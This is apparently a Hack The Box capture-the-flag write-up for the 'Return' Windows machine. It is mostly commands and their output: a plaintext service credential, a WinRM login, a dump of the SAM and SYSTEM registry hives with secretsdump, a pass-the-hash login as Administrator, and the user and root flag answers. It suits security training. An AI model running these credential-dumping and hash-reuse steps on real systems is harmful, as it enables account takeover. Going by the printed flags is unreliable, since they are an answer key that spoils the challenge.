# Hack The Box - Easy - Return


## Enumeration

- Command: sudo nmap 10.129.95.241 -sT -sV -sC -O -p- -oN nmap-tcp-scan.txt

- Command: sudo nmap 10.129.95.241 -sU -sV -sC --top-ports 1000 -oN nmap-udp-scan.txt

- Command: ffuf -u http://10.129.95.241/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -H "Host: 10.129.95.241" -ac -v -o ffuf-dir-enum.txt -of md

## Users - Credentials

svc-printer : 1edFg43012!!


## Initial Access

- Command: evil-winrm -i 10.129.95.241 -u svc-printer -p "1edFg43012\!\!"

On the current users Desktop we can find the user.txt


## User Flag

- Answer: 1b635febb9f5ef636e862a9595443f11

## Privilage Escalation


- Command: whoami /all

USER INFORMATION
----------------

User Name          SID
================== =============================================
return\svc-printer S-1-5-21-3750359090-2939318659-876128439-1103


GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ==================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Server Operators                   Alias            S-1-5-32-549 Mandatory group, Enabled by default, Enabled group
BUILTIN\Print Operators                    Alias            S-1-5-32-550 Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                         State
============================= =================================== =======
SeMachineAccountPrivilege     Add workstations to domain          Enabled
SeLoadDriverPrivilege         Load and unload device drivers      Enabled
SeSystemtimePrivilege         Change the system time              Enabled
SeBackupPrivilege             Back up files and directories       Enabled
SeRestorePrivilege            Restore files and directories       Enabled
SeShutdownPrivilege           Shut down the system                Enabled
SeChangeNotifyPrivilege       Bypass traverse checking            Enabled
SeRemoteShutdownPrivilege     Force shutdown from a remote system Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set      Enabled
SeTimeZonePrivilege           Change the time zone                Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.


- Command: net user

User accounts for \\

-------------------------------------------------------------------------------
Administrator            Guest                    krbtgt
svc-printer
The command completed with one or more errors.

- Command: whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                         State
============================= =================================== =======
SeMachineAccountPrivilege     Add workstations to domain          Enabled
SeLoadDriverPrivilege         Load and unload device drivers      Enabled
SeSystemtimePrivilege         Change the system time              Enabled
SeBackupPrivilege             Back up files and directories       Enabled
SeRestorePrivilege            Restore files and directories       Enabled
SeShutdownPrivilege           Shut down the system                Enabled
SeChangeNotifyPrivilege       Bypass traverse checking            Enabled
SeRemoteShutdownPrivilege     Force shutdown from a remote system Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set      Enabled
SeTimeZonePrivilege           Change the time zone                Enabled


- Winpeas ( File ): output.txt


- Command: reg save HKLM\SAM C:\Users\svc-printer\sam.hive

- Command: reg save HKLM\SYSTEM C:\Users\svc-printer\system.hive

- Command: python3 secretsdump.py -sam sam.hive -system system.hive LOCAL

Administrator:500:aad3b435b51404eeaad3b435b51404ee:34386a771aaca697f447754e4863d38a:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::


- Command: evil-winrm -i 10.129.95.241 -u Administrator -H 34386a771aaca697f447754e4863d38a


- Command: robocopy /B C:\Users\Administrator\Desktop . root.txt

## Root Flag

- Answer: 2329e5838d506888061886ca32bf7a45